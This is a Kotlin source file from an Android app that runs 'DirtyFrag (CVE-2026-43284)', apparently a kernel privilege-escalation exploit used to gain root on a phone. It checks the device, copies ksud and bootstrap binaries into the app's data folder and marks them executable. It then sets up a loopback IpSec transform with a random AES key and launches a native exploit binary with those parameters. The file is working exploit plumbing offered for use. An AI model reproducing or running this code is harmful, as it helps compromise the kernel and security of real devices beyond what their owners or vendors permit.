package com.iqooneo8.dirtyfrag

import android.content.Context
import android.net.IpSecAlgorithm
import android.net.IpSecManager
import android.net.IpSecTransform
import android.os.Build
import java.io.File
import java.io.IOException
import java.net.DatagramSocket
import java.net.InetAddress
import java.nio.file.Files
import java.nio.file.StandardCopyOption
import java.security.SecureRandom

/**
 * DirtyFrag (CVE-2026-43284) 的 Kotlin 实现。
 * 行为对照上游 mitschud/DirtyFrag app/src/main/java/df/root/ExploitRunner.java。
 */
object DirtyFragRunner {
    private const val PREFS_NAME = "dfroot"
    private const val PREF_SU_MANAGER = "su_manager"
    private const val NATIVE_BIN = "libdfroot.so"

    private fun systemProperty(key: String, def: String): String = try {
        val cls = Class.forName("android.os.SystemProperties")
        cls.getMethod("get", String::class.java, String::class.java)
            .invoke(null, key, def) as? String ?: def
    } catch (_: Exception) {
        def
    }

    private fun hasKsud(app: android.content.pm.ApplicationInfo): Boolean {
        val dir = app.nativeLibraryDir ?: return false
        return File(dir, "libksud.so").exists()
    }

    /** 管理器已安装且自带 libksud.so，才能作为 ksud 来源。 */
    fun managerReady(pm: android.content.pm.PackageManager, pkg: String): Boolean {
        val app = runCatching { pm.getApplicationInfo(pkg, 0) }.getOrNull() ?: return false
        return hasKsud(app)
    }

    @Synchronized
    fun run(ctx: Context, reporter: IReporter): Int {
        if (File("/dev/df").exists()) {
            reporter.report("already hooked, skipping")
            return 0
        }
        reportDeviceInfo(ctx, reporter)

        val logTag = systemProperty("persist.log.tag", "")
        if (logTag.isNotEmpty() && logTag[0].uppercaseChar() == 'S') {
            reporter.report("ERROR: Developer Options -> 'Log buffer size' is set to Off.")
            reporter.report("Change it to any other value and retry.")
            return 2
        }

        val bin = File(ctx.applicationInfo.nativeLibraryDir, NATIVE_BIN)
        if (!bin.exists()) {
            reporter.report("$NATIVE_BIN missing from nativeLibraryDir")
            return 2
        }

        val de = ctx.createDeviceProtectedStorageContext()
        val prefs = de.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        val suManager = prefs.getString(PREF_SU_MANAGER, null)
        if (suManager.isNullOrEmpty()) {
            reporter.report("no SU manager selected")
            return 2
        }
        val app = try {
            ctx.packageManager.getApplicationInfo(suManager, 0)
        } catch (_: Exception) {
            reporter.report("$suManager is no longer installed")
            return 2
        }
        if (!hasKsud(app)) {
            reporter.report("libksud.so not found in $suManager")
            return 2
        }

        // bootstrap.c 的 read_prefs() 读 /data/user_de/0/df.root/shared_prefs/dfroot.xml
        // 里的 su_manager / soft_reboot / disable_modules。显式写后两项：
        // 不软重启（管理器无法完成 soft reboot 会把已加载模块又卸掉），
        // 禁用模块（上游 FAQ 的 escape hatch，避免已装模块让本次启动崩溃）。
        prefs.edit()
            .putBoolean("soft_reboot", false)
            .putBoolean("disable_modules", true)
            .commit()

        stageAssets(ctx, suManager)

        val ipsec = ctx.getSystemService(Context.IPSEC_SERVICE) as? IpSecManager
            ?: throw IllegalStateException("IpSecManager unavailable (requires API 28+)")

        try {
            val encapSock = ipsec.openUdpEncapsulationSocket()
            val loopback = InetAddress.getByName("127.0.0.1")
            val spi = ipsec.allocateSecurityParameterIndex(loopback)
            val aesKey = ByteArray(32).also { SecureRandom().nextBytes(it) }
            val senderPort = DatagramSocket().use { it.localPort }

            val transform = IpSecTransform.Builder(ctx)
                .setEncryption(IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, aesKey))
                .setIpv4Encapsulation(encapSock, senderPort)
                .buildTransportModeTransform(loopback, spi)

            return try {
                runBinary(bin, reporter, encapSock.port, spi.spi, aesKey, senderPort)
            } finally {
                transform.close()
                spi.close()
                encapSock.close()
            }
        } catch (e: java.net.SocketException) {
            reporter.report("ERROR: socket failed (${e.message})")
            reporter.report("DIAG: 缺少 android.permission.INTERNET 或 vivo SELinux 禁止 untrusted_app 建 UDP socket。")
            reporter.report("DIAG: 本版已声明 INTERNET；若仍 EPERM，检查系统「联网控制/防火墙」是否禁了本 App。")
            return 2
        }
    }

    private fun reportDeviceInfo(ctx: Context, reporter: IReporter) {
        val version = try {
            @Suppress("DEPRECATION")
            ctx.packageManager.getPackageInfo(ctx.packageName, 0).versionName ?: "?"
        } catch (_: Exception) {
            "?"
        }
        reporter.report("app version: $version")
        reporter.report("manufacturer: ${Build.MANUFACTURER}")
        reporter.report("model: ${Build.MODEL}")
        reporter.report("android version: ${Build.VERSION.RELEASE}")
        reporter.report("security patch: ${Build.VERSION.SECURITY_PATCH}")
        reporter.report("kernel version: ${System.getProperty("os.version") ?: "unknown"}")
        reporter.report("")
    }

    private fun stageAssets(ctx: Context, suManagerPackage: String) {
        val app = ctx.packageManager.getApplicationInfo(suManagerPackage, 0)
        stageBin(ctx, File(app.nativeLibraryDir, "libksud.so"), "ksud")
        stageBin(ctx, File(ctx.applicationInfo.nativeLibraryDir, "libbootstrap.so"), "bootstrap")
    }

    private fun stageBin(ctx: Context, src: File, name: String) {
        if (!src.exists()) throw IOException("$src not found")
        // LKM 的 call_usermodehelper 与 bootstrap.c 硬编码
        // /data/user_de/0/df.root/，必须用 device-protected context 的包数据根。
        // 用 CE context 会落到 /data/user/0/df.root/files/，exec 会静默失败。
        val dest = File(ctx.createDeviceProtectedStorageContext().filesDir.parentFile, name)
        Files.copy(src.toPath(), dest.toPath(), StandardCopyOption.REPLACE_EXISTING)
        if (!dest.setExecutable(true, false)) {
            throw IOException("setExecutable failed: ${dest.absolutePath}")
        }
    }

    private fun runBinary(
        bin: File,
        reporter: IReporter,
        encapPort: Int,
        spi: Int,
        aesKey: ByteArray,
        senderPort: Int
    ): Int {
        val cmd = mutableListOf(
            bin.absolutePath,
            "--encap-port", encapPort.toString(),
            "--sender-port", senderPort.toString(),
            "--spi", Integer.toUnsignedString(spi),
            "--aes-key", hex(aesKey)
        )
        val pb = ProcessBuilder(cmd)
        pb.redirectErrorStream(true)
        val p = pb.start()
        p.inputStream.bufferedReader().forEachLine { reporter.report(it) }
        return p.waitFor()
    }

    private fun hex(b: ByteArray): String {
        val sb = StringBuilder(b.size * 2)
        for (x in b) sb.append(String.format("%02x", x))
        return sb.toString()
    }
}
